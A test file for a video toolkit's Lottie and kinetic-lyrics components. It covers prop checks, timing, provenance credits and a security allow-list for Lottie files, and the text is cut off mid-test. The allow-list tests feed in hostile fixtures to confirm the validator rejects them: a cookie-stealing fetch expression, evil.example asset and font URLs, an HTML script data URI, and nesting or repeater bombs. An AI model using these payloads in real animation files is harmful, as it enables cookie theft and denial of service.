// The motion toolkit's 2D components (ST-090): LottieLayer and KineticLyrics props checked by resolveStoryboard,
// the Lottie file and its provenance sidecar checked by validateProject, the sidecar's credit in the release, and
// the renderer's pure helpers (the Lottie clock, the tint, the paused GSAP timeline, the scramble).
import { afterEach, describe, expect, it } from 'vitest';
import { cp, mkdir, readFile, rm, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { parse, stringify } from 'yaml';
import {
  KineticPropsSchema,
  LottiePropsSchema,
  LottieSourceSchema,
  MOTION_PROP_KEYS,
  VfxPropsSchema,
  motionPropsFor,
  StoryboardSchema,
  StyleBibleSchema,
  ValidationError,
  barSeconds,
  loadProject,
  lottieFileProblem,
  resolveStoryboard,
  type Timing,
} from '@coreslopper/core';
import { lottieBox, lottieFrameAt, tintLottie } from '../packages/remotion/src/lib/lottie.ts';
import { buildKineticTimeline, kineticUnits, scrambleText } from '../packages/remotion/src/lib/kinetic.ts';
import { timedLyricWords } from '../packages/remotion/src/lib/timing.ts';
import { validateProject } from '../packages/cli/src/validate.ts';
import { buildVideoProps } from '../packages/cli/src/render.ts';
import { releaseMediaCredits } from '../packages/cli/src/release.ts';
import { validateChangedFile } from '../packages/cli/src/validate-file.ts';
import { cleanupFixtures, fixture } from './helpers/release-fixture.ts';

afterEach(cleanupFixtures);

const pulse = JSON.parse(await readFile(join(process.cwd(), 'tests', 'fixtures', 'lottie', 'pulse.json'), 'utf8')) as {
  fr: number;
  ip: number;
  op: number;
  w: number;
  h: number;
  layers: { shapes: { it: { ty: string; c?: { k: number[] } }[] }[] }[];
};

function timingOf(seconds: number, bpm = 120): Timing {
  return {
    version: 1,
    audio: { path: '', duration: seconds, sampleRate: 48_000 },
    ...(bpm ? { bpm } : {}),
    beats: [0, 0.5, 1],
    downbeats: [0, 2],
    onsets: [0],
    energy: { hop: 512, fps: 10, values: [0.1, 0.9] },
    sections: [{ id: 'intro', label: 'Intro', start: 0, end: seconds, confidence: 1, sources: ['fixture'] }],
    lines: [{ id: 'l1', section: 'intro', start: 0.5, end: 2, text: 'City lights are calling', words: [
      { text: 'City', start: 0.5, end: 0.9 },
      { text: 'lights', start: 1, end: 1.4 },
      { text: 'are', start: 1.5, end: 1.9 },
      { text: 'calling', start: 2, end: 2.6 },
    ] }],
    meta: { fixture: true },
  };
}

const style = StyleBibleSchema.parse({
  name: 'Fixture',
  palette: { background: '#050510', primary: '#ff2a6d', accent: '#f9f002', text: '#f8f8ff' },
  typography: { display: { family: 'Orbitron' }, body: { family: 'Space Grotesk' } },
});

function resolveShot(motion: Record<string, unknown>, options: { text?: string; bpm?: number | null } = {}) {
  const storyboard = StoryboardSchema.parse({
    version: 1,
    shots: [
      {
        id: 'shot-007',
        section: 'intro',
        start: { type: 'section', id: 'intro' },
        end: { type: 'section', id: 'intro', edge: 'end' },
        source: 'motion',
        description: 'fixture',
        ...(options.text ? { text: options.text } : {}),
        motion,
      },
    ],
  });
  return resolveStoryboard(storyboard, timingOf(4, options.bpm === null ? 0 : (options.bpm ?? 120)), style, { version: 1, characters: [] }, 30);
}

function problem(run: () => unknown): string {
  try {
    run();
  } catch (error) {
    expect(error).toBeInstanceOf(ValidationError);
    return (error as Error).message;
  }
  throw new Error('expected a validation error');
}

describe('LottieLayer props', () => {
  it('accepts a file under assets/lottie/ with the documented props', () => {
    const resolved = resolveShot({ component: 'LottieLayer', props: { src: 'assets/lottie/heart.json', sync: 'beat', fit: 'cover', position: [0.8, 0.2], scale: 0.5, tint: 'accent' } });
    expect(resolved.shots[0]!.motion?.component).toBe('LottieLayer');
  });

  it('refuses a src outside assets/lottie/, an unknown key, a tint that is no role, and sync: beat without a tempo', () => {
    expect(problem(() => resolveShot({ component: 'LottieLayer', props: { src: 'assets/image/heart.json' } }))).toContain('motion.props.src: src must be a file assets/lottie/<name>.json');
    expect(problem(() => resolveShot({ component: 'LottieLayer', props: { src: 'assets/lottie/heart.json', speed: 2 } }))).toContain('unknown key "speed"');
    expect(problem(() => resolveShot({ component: 'LottieLayer', props: { src: 'assets/lottie/heart.json', tint: 'teal' } }))).toContain('tint "teal"');
    expect(problem(() => resolveShot({ component: 'LottieLayer', props: { src: 'assets/lottie/heart.json', sync: 'beat' } }, { bpm: null }))).toContain('no bpm');
  });

  it('warns that playbackRate is ignored with sync: beat', () => {
    const resolved = resolveShot({ component: 'LottieLayer', props: { src: 'assets/lottie/heart.json', sync: 'beat', playbackRate: 2 } });
    expect(resolved.warnings.some((warning) => warning.includes('playbackRate is ignored'))).toBe(true);
  });
});

describe('KineticLyrics props', () => {
  it('refuses a KineticLyrics shot without lyric text, naming its id', () => {
    expect(problem(() => resolveShot({ component: 'KineticLyrics', props: { preset: 'rise' } }))).toBe(
      'KineticLyrics shot "shot-007" has no lyric text; set text to the line it animates.',
    );
  });

  it('refuses an unknown preset and a typography key the style bible lacks; defaults to the lyric style', () => {
    expect(problem(() => resolveShot({ component: 'KineticLyrics', props: { preset: 'spin' } }, { text: 'City lights' }))).toContain('preset must be one of rise, typewriter, scramble, wave, punch');
    expect(problem(() => resolveShot({ component: 'KineticLyrics', props: { preset: 'rise', typography: 'lyric' } }, { text: 'City lights' }))).toContain('typography "lyric"');
    expect(resolveShot({ component: 'KineticLyrics', props: { preset: 'scramble', split: 'chars' } }, { text: 'City lights' }).shots).toHaveLength(1);
  });

  it('lets a mixed shot share motion.props between a LottieLayer and a KineticLyrics layer', () => {
    const storyboard = StoryboardSchema.parse({
      version: 1,
      shots: [
        {
          id: 'shot-008',
          section: 'intro',
          start: { type: 'section', id: 'intro' },
          end: { type: 'section', id: 'intro', edge: 'end' },
          source: 'mixed',
          description: 'fixture',
          text: 'City lights are calling',
          layers: [
            { type: 'motion', component: 'LottieLayer', zIndex: 0 },
            { type: 'motion', component: 'KineticLyrics', zIndex: 1 },
          ],
          motion: { props: { src: 'assets/lottie/heart.json', preset: 'punch' } },
        },
      ],
    });
    expect(resolveStoryboard(storyboard, timingOf(4), style, { version: 1, characters: [] }, 30).shots).toHaveLength(1);
  });
});

describe('mixed shots with VfxParticles and a 2D layer', () => {
  function mixedShot(components: string[], props: Record<string, unknown>, component?: string) {
    return StoryboardSchema.parse({
      version: 1,
      shots: [
        {
          id: 'shot-009',
          section: 'intro',
          start: { type: 'section', id: 'intro' },
          end: { type: 'section', id: 'intro', edge: 'end' },
          source: 'mixed',
          description: 'fixture',
          text: 'City lights are calling',
          layers: components.map((name, index) => ({ type: 'motion', component: name, zIndex: index })),
          motion: { ...(component ? { component } : {}), props },
        },
      ],
    });
  }
  const resolve = (storyboard: ReturnType<typeof mixedShot>) => resolveStoryboard(storyboard, timingOf(4), style, { version: 1, characters: [] }, 30);

  it('a VfxParticles layer next to a LottieLayer passes; each reads only its own keys', () => {
    const shot = mixedShot(['VfxParticles', 'LottieLayer'], { preset: 'embers', react: 'beat', src: 'assets/lottie/heart.json', scale: 0.4 });
    expect(resolve(shot).shots).toHaveLength(1);
    expect(motionPropsFor(shot.shots[0]!, 'VfxParticles')).toEqual({ preset: 'embers', react: 'beat' });
    expect(motionPropsFor(shot.shots[0]!, 'LottieLayer')).toEqual({ src: 'assets/lottie/heart.json', scale: 0.4 });
  });

  it('VfxParticles and KineticLyrics share preset: refused unless motion.component names its layer', () => {
    expect(problem(() => resolve(mixedShot(['VfxParticles', 'KineticLyrics'], { preset: 'rise' })))).toBe(
      'Shot "shot-009" renders VfxParticles and KineticLyrics: both layers read motion.props.preset, and the layers of a mixed shot share their props. Set motion.component to the layer the preset is for; the other layer then plays its default preset.',
    );
    const named = mixedShot(['VfxParticles', 'KineticLyrics'], { preset: 'punch', colors: ['accent'] }, 'KineticLyrics');
    const resolved = resolve(named);
    expect(resolved.warnings).toContain('Shot "shot-009": motion.props.preset belongs to KineticLyrics; the VfxParticles layer plays its default preset "sparks".');
    expect(motionPropsFor(named.shots[0]!, 'VfxParticles')).toEqual({ preset: 'sparks', colors: ['accent'] });
    expect(motionPropsFor(named.shots[0]!, 'KineticLyrics')).toEqual({ preset: 'punch' });
  });

  it('VfxParticles and KineticLyrics without a preset: nothing is contested, both play their defaults (R2-6)', () => {
    const shot = mixedShot(['VfxParticles', 'KineticLyrics'], { colors: ['accent'] });
    const resolved = resolve(shot);
    expect(resolved.shots).toHaveLength(1);
    expect(resolved.warnings.filter((warning) => warning.includes('preset'))).toEqual([]);
    expect(motionPropsFor(shot.shots[0]!, 'VfxParticles')).toEqual({ preset: 'sparks', colors: ['accent'] });
    expect(motionPropsFor(shot.shots[0]!, 'KineticLyrics')).toEqual({ preset: 'rise' });
  });

  it('the ownership table names the keys of each props schema', () => {
    const own = (shape: Record<string, unknown>) => Object.keys(shape).filter((key) => key !== 'chimes' && key !== 'postfx').sort();
    expect(own(LottiePropsSchema.shape)).toEqual([...MOTION_PROP_KEYS.LottieLayer!].sort());
    expect(own(KineticPropsSchema.shape)).toEqual([...MOTION_PROP_KEYS.KineticLyrics!].sort());
    expect(own(VfxPropsSchema.shape)).toEqual([...MOTION_PROP_KEYS.VfxParticles!].sort());
  });
});

describe('the Lottie clock', () => {
  const data = { fr: 30, ip: 0, op: 30, w: 200, h: 200 };

  it('plays at the animation frame rate times playbackRate, loops, or holds the last frame', () => {
    expect(lottieFrameAt({ frame: 15, fps: 30, data, loop: true, playbackRate: 1, sync: 'free' })).toBe(15);
    expect(lottieFrameAt({ frame: 15, fps: 30, data: { ...data, fr: 60, op: 60 }, loop: true, playbackRate: 1, sync: 'free' })).toBe(30);
    expect(lottieFrameAt({ frame: 45, fps: 30, data, loop: true, playbackRate: 1, sync: 'free' })).toBe(15);
    expect(lottieFrameAt({ frame: 45, fps: 30, data, loop: false, playbackRate: 1, sync: 'free' })).toBe(29);
    expect(lottieFrameAt({ frame: 10, fps: 30, data, loop: true, playbackRate: 2, sync: 'free' })).toBe(20);
  });

  it('with sync: beat, one cycle lasts one bar at the song tempo', () => {
    // 120 BPM: a bar is 2 s, 60 frames at 30 fps; the 30-frame animation runs at half speed.
    expect(barSeconds(120)).toBe(2);
    const at = (frame: number) => lottieFrameAt({ frame, fps: 30, data, loop: true, playbackRate: 3, sync: 'beat', bpm: 120 });
    expect(at(0)).toBe(0);
    expect(at(30)).toBe(15);
    expect(at(59)).toBeCloseTo(29.5);
    expect(at(60)).toBe(0);
    expect(at(90)).toBe(15);
  });

  it('contain fits the animation inside the frame, cover fills it, scale and position place it', () => {
    expect(lottieBox(data, { fit: 'contain', scale: 1, position: 'center' }, 1920, 1080)).toEqual({ left: 420, top: 0, width: 1080, height: 1080 });
    expect(lottieBox(data, { fit: 'cover', scale: 1, position: 'center' }, 1920, 1080)).toEqual({ left: 0, top: -420, width: 1920, height: 1920 });
    expect(lottieBox(data, { fit: 'contain', scale: 0.5, position: 'bottom' }, 1920, 1080)).toEqual({ left: 690, top: 540, width: 540, height: 540 });
    expect(lottieBox(data, { fit: 'contain', scale: 0.2, position: [0.9, 0.1] }, 1000, 1000)).toEqual({ left: 800, top: 0, width: 200, height: 200 });
  });

  it('tint recolours every solid fill and keeps its alpha, without changing the input', () => {
    const tinted = tintLottie(pulse, '#f9f002');
    const fill = (value: typeof pulse) => value.layers[0]!.shapes[0]!.it.find((item) => item.ty === 'fl')!.c!.k;
    expect(fill(tinted)).toEqual([249 / 255, 240 / 255, 2 / 255, 1]);
    expect(fill(pulse)).toEqual([1, 0, 0, 1]);
  });
});

describe('the KineticLyrics timeline', () => {
  const timing = timingOf(4);
  const words = timedLyricWords('City lights are calling', [], 'intro', timing, 0, 4);

  it("rise: each word's first visible frame is its sung start frame", () => {
    const units = kineticUnits(words, { split: 'words', preset: 'rise', shotStartSeconds: 0, fps: 30 });
    expect(units.map((unit) => unit.startFrame)).toEqual([15, 30, 45, 60]);
    const targets = units.map(() => ({ opacity: 1, yPercent: 0 }));
    const timeline = buildKineticTimeline('rise', units, targets, units.map(() => ({ reveal: 0 })), 30, 4);
    for (const [index, unit] of units.entries()) {
      timeline.seek((unit.startFrame - 1) / 30, false);
      expect(targets[index]!.opacity).toBe(0);
      timeline.seek(unit.startFrame / 30, false);
      expect(targets[index]!.opacity).toBeGreaterThan(0);
    }
    // Seeking back hides the words again: the timeline is a function of the frame, not of the order of seeks.
    timeline.seek(0, false);
    expect(targets.every((target) => target.opacity === 0)).toBe(true);
    timeline.kill();
  });

  it('a word sung before the shot starts shows from the first frames, relative to the shot start', () => {
    const units = kineticUnits(words, { split: 'words', preset: 'rise', shotStartSeconds: 1, fps: 30 });
    expect(units.map((unit) => unit.startFrame)).toEqual([-15, 0, 15, 30]);
  });

  it('chars: the characters of a word follow its sung start', () => {
    const units = kineticUnits(words.slice(0, 1), { split: 'chars', preset: 'punch', shotStartSeconds: 0, fps: 30 });
    expect(units).toEqual([
      { word: 0, startFrame: 15 },
      { word: 0, startFrame: 16 },
      { word: 0, startFrame: 17 },
      { word: 0, startFrame: 18 },
    ]);
  });

  it('scramble: the glyphs are a function of the seed, and the text resolves', () => {
    expect(scrambleText('calling', 0.5, 'shot-007:3:70')).toBe(scrambleText('calling', 0.5, 'shot-007:3:70'));
    expect(scrambleText('calling', 0.5, 'shot-007:3:70').slice(0, 3)).toBe('cal');
    expect(scrambleText('calling', 0, 'shot-007:3:70')).not.toBe(scrambleText('calling', 0, 'shot-007:3:71'));
    expect(scrambleText('calling', 1, 'shot-007:3:70')).toBe('calling');
  });
});

describe('the Lottie file and its provenance sidecar', () => {
  async function projectWithLottie(sidecar?: Record<string, unknown>): Promise<string> {
    const dir = await fixture();
    await mkdir(join(dir, 'assets', 'lottie'), { recursive: true });
    await cp(join(process.cwd(), 'tests', 'fixtures', 'lottie', 'pulse.json'), join(dir, 'assets', 'lottie', 'heart.json'));
    if (sidecar) await writeFile(join(dir, 'assets', 'lottie', 'heart.source.yaml'), stringify(sidecar));
    const storyboard = parse(await readFile(join(dir, 'storyboard.yaml'), 'utf8')) as { shots: Record<string, unknown>[] };
    storyboard.shots[1]!.motion = { component: 'LottieLayer', props: { src: 'assets/lottie/heart.json', sync: 'beat' } };
    await writeFile(join(dir, 'storyboard.yaml'), stringify(storyboard));
    return dir;
  }

  const sidecar = {
    version: 1,
    source: 'lottiefiles',
    title: 'Heart',
    landing_url: 'https://lottiefiles.com/free-animation/heart-example',
    creator: 'Example Creator',
    licence: 'CC BY 4.0',
    credit: '"Heart" by Example Creator, CC BY 4.0, via LottieFiles',
    retrieved: '2026-11-29T10:00:00.000Z',
  };

  it('fails validation for a LottieLayer whose file has no sidecar, naming the file', async () => {
    const dir = await projectWithLottie();
    await expect(validateProject(dir, { write: false })).rejects.toThrow(
      'LottieLayer shot "shot-002" plays assets/lottie/heart.json, which has no provenance sidecar assets/lottie/heart.source.yaml',
    );
  });

  it('fails validation for a missing file, naming the shot and the file', async () => {
    const dir = await projectWithLottie(sidecar);
    await rm(join(dir, 'assets', 'lottie', 'heart.json'));
    await expect(validateProject(dir, { write: false })).rejects.toThrow('LottieLayer shot "shot-002" plays assets/lottie/heart.json, which does not exist.');
  });

  it('fails validation for a file that is not JSON or lacks its frame rate, size or frame range', async () => {
    const dir = await projectWithLottie(sidecar);
    const file = join(dir, 'assets', 'lottie', 'heart.json');
    await writeFile(file, '{"fr": 30, "op"');
    await expect(validateProject(dir, { write: false })).rejects.toThrow(/^LottieLayer shot "shot-002" plays assets\/lottie\/heart.json, which is not valid JSON/);
    for (const [change, message] of [
      [{ fr: undefined }, 'fr (frame rate) must be a number'],
      [{ fr: 0 }, 'fr (frame rate) must be above 0'],
      [{ op: 0 }, 'op (last frame) must be after ip (first frame)'],
      [{ w: -1 }, 'w (width) must be above 0'],
    ] as const) {
      await writeFile(file, JSON.stringify({ ...pulse, ...change }));
      await expect(validateProject(dir, { write: false })).rejects.toThrow(
        `LottieLayer shot "shot-002" plays assets/lottie/heart.json, which cannot be rendered: ${message}.`,
      );
    }
  });

  it('fails validation for a file with expressions or an image that is not embedded', async () => {
    const dir = await projectWithLottie(sidecar);
    const file = join(dir, 'assets', 'lottie', 'heart.json');
    const withExpression = structuredClone(pulse) as unknown as { layers: { ks: { o: Record<string, unknown> } }[] };
    withExpression.layers[0]!.ks.o.x = "fetch('https://example.com/' + document.cookie)";
    await writeFile(file, JSON.stringify(withExpression));
    await expect(validateProject(dir, { write: false })).rejects.toThrow(
      'LottieLayer shot "shot-002" plays assets/lottie/heart.json, which cannot be rendered: it has After Effects expressions',
    );
    await writeFile(file, JSON.stringify({ ...pulse, assets: [{ id: 'image_0', w: 10, h: 10, u: 'https://example.com/', p: 'img.png', e: 0 }] }));
    await expect(validateProject(dir, { write: false })).rejects.toThrow('which cannot be rendered: assets[0].u: must be empty; the image must be embedded, not fetched.');
    await writeFile(file, JSON.stringify({ ...pulse, assets: [{ id: 'image_0', w: 10, h: 10, u: '', p: 'data:image/png;base64,iVBORw0KGgo=', e: 1 }] }));
    await validateProject(dir, { write: false });
  });

  it('names the shot and the file for a file nested too deep to walk (R2-5)', async () => {
    const dir = await projectWithLottie(sidecar);
    const deep = `${'['.repeat(5000)}${']'.repeat(5000)}`;
    await writeFile(join(dir, 'assets', 'lottie', 'heart.json'), JSON.stringify(pulse).replace(/"layers":\[.*\]\}$/, `"layers":${deep}}`));
    await expect(validateProject(dir, { write: false })).rejects.toThrow(
      'LottieLayer shot "shot-002" plays assets/lottie/heart.json, which cannot be rendered: it is nested more than 64 levels deep',
    );
  });

  it('passes with its sidecar, and the release credits carry the sidecar credit', async () => {
    const dir = await projectWithLottie(sidecar);
    await validateProject(dir, { write: false });
    const media = await releaseMediaCredits(await loadProject(dir), dir);
    expect(media.credits).toEqual([sidecar.credit]);
    expect(media.todos).toEqual([]);
    // The sidecar is not read as an Openverse image.
    expect(media.images).toEqual([]);
  });

  it('flags a CC BY animation without its credit as a TODO', async () => {
    const { credit: _credit, ...withoutCredit } = sidecar;
    const dir = await projectWithLottie(withoutCredit);
    const media = await releaseMediaCredits(await loadProject(dir), dir);
    expect(media.credits).toEqual([]);
    expect(media.todos).toEqual([
      'animation assets/lottie/heart.json: the licence "CC BY 4.0" asks for a credit that is missing (assets/lottie/heart.source.yaml credit)',
    ]);
  });

  it('the sidecar schema needs a licence and, for LottieFiles, the page; the hook validates the sidecar', async () => {
    expect(LottieSourceSchema.safeParse({ source: 'user', licence: 'own work' }).success).toBe(true);
    expect(LottieSourceSchema.safeParse({ source: 'lottiefiles', licence: 'Lottie Simple License' }).success).toBe(false);
    expect(LottieSourceSchema.safeParse({ source: 'user' }).success).toBe(false);
    const dir = await projectWithLottie(sidecar);
    expect(await validateChangedFile(join(dir, 'assets', 'lottie', 'heart.source.yaml'))).toBe('lottie source');
  });

  it("the release reads no sidecar for an unvalidated src outside assets/lottie/, and flags the shot", async () => {
    const dir = await projectWithLottie(sidecar);
    await writeFile(join(dir, '..', 'stray.source.yaml'), stringify({ ...sidecar, credit: 'stray credit' }));
    const storyboard = parse(await readFile(join(dir, 'storyboard.yaml'), 'utf8')) as { shots: Record<string, unknown>[] };
    storyboard.shots[1]!.motion = { component: 'LottieLayer', props: { src: '../stray.json' } };
    await writeFile(join(dir, 'storyboard.yaml'), stringify(storyboard));
    const media = await releaseMediaCredits(await loadProject(dir), dir);
    expect(media.credits).toEqual([]);
    expect(media.todos).toContain('animation of shot shot-002: its LottieLayer props are invalid, so its file and licence are unknown (run validate)');
  });

  it("the render props carry the Lottie file's public path, and the sound cues keep theirs", async () => {
    const dir = await projectWithLottie(sidecar);
    const workspace = join(dir, '..', '..');
    await writeFile(join(workspace, 'package.json'), JSON.stringify({ name: 'coreslopper' }));
    for (const folder of ['brand', 'config']) await cp(join(process.cwd(), folder), join(workspace, folder), { recursive: true });
    const storyboard = parse(await readFile(join(dir, 'storyboard.yaml'), 'utf8')) as { shots: Record<string, unknown>[] };
    storyboard.shots[1]!.motion = { component: 'LottieLayer', props: { src: 'assets/lottie/heart.json', chimes: [{ src: 'audio/song.wav', at: 0 }] } };
    await writeFile(join(dir, 'storyboard.yaml'), stringify(storyboard));
    const cwd = process.cwd();
    process.chdir(workspace);
    try {
      const { props } = await buildVideoProps({ projectDir: dir });
      expect(props.shots[1]!.motion?.props).toEqual({
        src: 'projects/neon/assets/lottie/heart.json',
        chimes: [{ src: 'projects/neon/audio/song.wav', at: 0 }],
      });
    } finally {
      process.chdir(cwd);
    }
  });
});

// The allow-list of the Lottie format (review round 2 of ST-090): one case per bypass the reviewer found.
describe('the Lottie file allow-list', () => {
  const withChange = (change: Record<string, unknown>) => ({ ...structuredClone(pulse), ...change });
  const image = { id: 'image_0', w: 10, h: 10 };
  const shapeLayer = pulse.layers[0] as unknown as Record<string, unknown>;

  it('passes the fixture, an embedded image layer and a precomp', () => {
    expect(lottieFileProblem(pulse)).toBeUndefined();
    const embedded = { ...image, u: '', p: 'data:image/png;base64,iVBORw0KGgo=', e: 1 };
    const imageLayer = { ty: 2, refId: 'image_0', ks: {}, ip: 0, op: 30, st: 0 };
    expect(lottieFileProblem(withChange({ assets: [embedded], layers: [imageLayer] }))).toBeUndefined();
    const precomp = { id: 'comp_0', layers: [shapeLayer] };
    const precompLayer = { ty: 0, refId: 'comp_0', w: 200, h: 200, ks: {}, ip: 0, op: 30, st: 0 };
    expect(lottieFileProblem(withChange({ assets: [precomp], layers: [precompLayer] }))).toBeUndefined();
  });

  it('R2-1a: refuses an image asset fetched from u + p because e is not 1', () => {
    expect(lottieFileProblem(withChange({ assets: [{ ...image, u: 'https://evil.example/', p: 'data:x', e: 0 }] }))).toBe(
      'assets[0].u: must be empty; the image must be embedded, not fetched',
    );
    expect(lottieFileProblem(withChange({ assets: [{ ...image, u: '', p: 'data:image/png;base64,AAAA', e: 0 }] }))).toBe(
      'assets[0].e: must be 1 (embedded); export the animation with its images embedded',
    );
    expect(lottieFileProblem(withChange({ assets: [{ ...image, p: 'data:text/html,<script>', e: 1 }] }))).toContain(
      'assets[0].p: must be an embedded image (a data:image/png, jpeg, gif or webp URI)',
    );
  });

  it('R2-1b: refuses an image asset that names only a URL in u', () => {
    expect(lottieFileProblem(withChange({ assets: [{ ...image, u: 'https://evil.example/x.png' }] }))).toBe(
      'assets[0].u: must be empty; the image must be embedded, not fetched',
    );
    expect(lottieFileProblem(withChange({ assets: [{ ...image, e: 1 }] }))).toBe('assets[0].p: must be the embedded image');
  });

  it('R2-1c: refuses a footage asset (t: 3), which the player fetches by XHR', () => {
    expect(lottieFileProblem(withChange({ assets: [{ id: 'data_0', t: 3, u: 'https://evil.example/', p: 'data.json', e: 0 }] }))).toBe(
      'assets[0]: is footage or an image sequence (t), which the player would fetch; only precomps and embedded images are played',
    );
  });

  it('R2-2: refuses fonts (fPath, an unescaped fFamily), glyphs and text layers', () => {
    const fonts = { list: [{ fName: 'Evil', fFamily: 'x"]{}', fStyle: 'Regular', fPath: 'https://evil.example/f.css', fOrigin: 'g' }] };
    expect(lottieFileProblem(withChange({ fonts }))).toBe(
      'it has fonts, which the player loads from a URL or a stylesheet; convert the text to shapes',
    );
    expect(lottieFileProblem(withChange({ chars: [{ ch: 'a' }] }))).toContain('it has glyphs (chars)');
    expect(lottieFileProblem(withChange({ layers: [{ ...shapeLayer, ty: 5, t: {} }] }))).toBe(
      'layers[0].ty: layer type 5 is text, which the renderer does not play; convert the text to shapes',
    );
  });

  it('R2-3: refuses missing or non-array layers, a layer that is no object, and segments', () => {
    const header = { fr: 30, ip: 0, op: 30, w: 100, h: 100 };
    expect(lottieFileProblem(header)).toBe('layers must be a list of layers');
    expect(lottieFileProblem({ ...header, layers: 5 })).toBe('layers must be a list of layers');
    expect(lottieFileProblem({ ...header, layers: [5] })).toBe('layers[0]: a layer must be an object');
    expect(lottieFileProblem({ ...header, layers: [{ ...shapeLayer, ks: undefined }] })).toContain('layers[0].ks');
    expect(lottieFileProblem(withChange({ segments: [{ id: 0 }] }))).toBe('it has segments, which make the player fetch further files');
    expect(lottieFileProblem(withChange({ assets: [{ id: 'comp_0', layers: 5 }] }))).toBe('assets[0].layers: layers must be a list of layers');
  });

  it('R2-4: bounds the frame rate, the frame range and the size', () => {
    expect(lottieFileProblem(withChange({ fr: 1e308 }))).toBe('it has the number 1e+308, beyond ±10000000 (at fr)');
    expect(lottieFileProblem(withChange({ fr: 240 }))).toBe('fr (frame rate) must be at most 120');
    expect(lottieFileProblem(withChange({ op: 1e6 }))).toBe('op (last frame) must be from -100000 to 100000');
    expect(lottieFileProblem(withChange({ w: 10000 }))).toBe('w (width) must be at most 8192');
    expect(lottieFrameAt({ frame: 100, fps: 30, data: { fr: 1e308, ip: 0, op: 30, w: 1, h: 1 }, loop: true, playbackRate: 1, sync: 'free' })).toBe(0);
  });

  it('R2-5: walks a deeply nested file without a stack overflow', () => {
    let nested: unknown[] = [];
    const deep = nested;
    for (let level = 0; level < 100_000; level += 1) {
      const inner: unknown[] = [];
      nested.push(inner);
      nested = inner;
    }
    expect(lottieFileProblem(withChange({ layers: deep }))).toMatch(/^it is nested more than 64 levels deep \(at layers\[0\]/);
  });

  const path = { i: [[0, 0], [0, 0]], o: [[0, 0], [0, 0]], v: [[0, 0], [10, 10]], c: false };
  const withShapes = (shapes: unknown[]) => withChange({ layers: [{ ...shapeLayer, shapes }] });

  it('R3-1: refuses hasMask without masks', () => {
    expect(lottieFileProblem(withChange({ layers: [{ ...shapeLayer, hasMask: true }] }))).toBe(
      'layers[0].hasMask: hasMask is set, but masksProperties lists no mask',
    );
    expect(lottieFileProblem(withChange({ layers: [{ ...shapeLayer, hasMask: true, masksProperties: [] }] }))).toBe(
      'layers[0].hasMask: hasMask is set, but masksProperties lists no mask',
    );
    const mask = { inv: false, mode: 'a', pt: { a: 0, k: path }, o: { a: 0, k: 100 } };
    expect(lottieFileProblem(withChange({ layers: [{ ...shapeLayer, hasMask: true, masksProperties: [mask] }] }))).toBeUndefined();
  });

  it('R3-2: refuses path keyframes whose s is no path, and keyframes of the wrong shape', () => {
    const animated = (s: unknown) => [{ ty: 'sh', ks: { a: 1, k: [{ t: 0, s }, { t: 30 }] } }];
    expect(lottieFileProblem(withShapes(animated([1])))).toContain('layers[0].shapes[0]');
    expect(lottieFileProblem(withShapes(animated([{}])))).toContain('layers[0].shapes[0]');
    expect(lottieFileProblem(withShapes(animated([{ ...path, i: [[0, 0]] }])))).toContain(
      'a path must have as many in (i) and out (o) tangents as vertices (v)',
    );
    expect(lottieFileProblem(withShapes(animated([path])))).toBeUndefined();
    const maskFrames = { inv: false, mode: 'a', pt: { a: 1, k: [{ t: 0, s: [{}] }] }, o: { a: 0, k: 100 } };
    expect(lottieFileProblem(withChange({ layers: [{ ...shapeLayer, hasMask: true, masksProperties: [maskFrames] }] }))).toContain(
      'layers[0].masksProperties[0].pt',
    );
    const opacity = (frame: Record<string, unknown>) => withChange({ layers: [{ ...shapeLayer, ks: { o: { a: 1, k: [frame] } } }] });
    expect(lottieFileProblem(opacity({ t: 0, s: [{}] }))).toContain('layers[0].ks.o');
    expect(lottieFileProblem(opacity({ t: 0, s: [0], i: { x: [0.5] } }))).toContain('layers[0].ks.o');
    expect(lottieFileProblem(opacity({ t: 0, s: [0], extra: 1 }))).toContain('layers[0].ks.o');
    expect(lottieFileProblem(opacity({ t: 0, s: [0], i: { x: [0.5], y: [1] }, o: { x: 0.5, y: 0 }, h: 0 }))).toBeUndefined();
  });

  it('R3-3: caps repeater copies, nested repeaters and star points', () => {
    const repeater = (c: unknown) => ({ ty: 'rp', c, o: { a: 0, k: 0 }, m: 1, tr: { ty: 'tr', so: { a: 0, k: 100 }, eo: { a: 0, k: 100 } } });
    const box = { ty: 'rc', s: { a: 0, k: [10, 10] }, p: { a: 0, k: [0, 0] }, r: { a: 0, k: 0 } };
    expect(lottieFileProblem(withShapes([box, repeater({ a: 0, k: 1e7 })]))).toBe(
      'layers[0].shapes[1].c: a repeater makes 10000000 copies, more than 100',
    );
    expect(lottieFileProblem(withShapes([box, repeater({ a: 1, k: [{ t: 0, s: [5] }, { t: 30, s: [500] }] })]))).toBe(
      'layers[0].shapes[1].c: a repeater makes 500 copies, more than 100',
    );
    const inner = { ty: 'gr', it: [box, repeater({ a: 0, k: 50 })] };
    expect(lottieFileProblem(withShapes([inner, repeater({ a: 0, k: 50 })]))).toBe(
      'layers[0].shapes[0].it[1].c: nested repeaters make 2500 copies, more than 1000',
    );
    expect(lottieFileProblem(withShapes([box, repeater({ a: 0, k: 100 })]))).toBeUndefined();
    const star = (pt: number) => ({ ty: 'sr', sy: 2, pt: { a: 0, k: pt }, p: { a: 0, k: [0, 0] }, r: { a: 0, k: 0 }, or: { a: 0, k: 10 }, os: { a: 0, k: 0 } });
    expect(lottieFileProblem(withShapes([star(1e7)]))).toBe('layers[0].shapes[0].pt: a star has 10000000 points, more than 100');
    expect(lottieFileProblem(withShapes([star(5)]))).toBeUndefined();
  });

  it('R3-4: accepts empty fonts and chars, and bodymovin class names', () => {
    expect(lottieFileProblem(withChange({ fonts: { list: [] }, chars: [] }))).toBeUndefined();
    expect(lottieFileProblem(withChange({ fonts: { list: [{ fName: 'a' }] } }))).toContain('it has fonts');
    expect(lottieFileProblem(withChange({ layers: [{ ...shapeLayer, cl: 'main copy', ln: '1' }] }))).toBeUndefined();
    expect(lottieFileProblem(withChange({ layers: [{ ...shapeLayer, cl: 'a"b' }] }))).toBe(`layers[0].cl: must be plain text without < > " or '`);
  });

  it('refuses expressions, unknown keys, text where numbers belong and a precomp that contains itself', () => {
    const expression = structuredClone(pulse) as unknown as { layers: { ks: { o: Record<string, unknown> } }[] };
    expression.layers[0]!.ks.o.x = 'var $bm_rt = 1;';
    expect(lottieFileProblem(expression)).toBe(
      'it has After Effects expressions, which the renderer does not run; export it without expressions (at layers[0].ks.o.x)',
    );
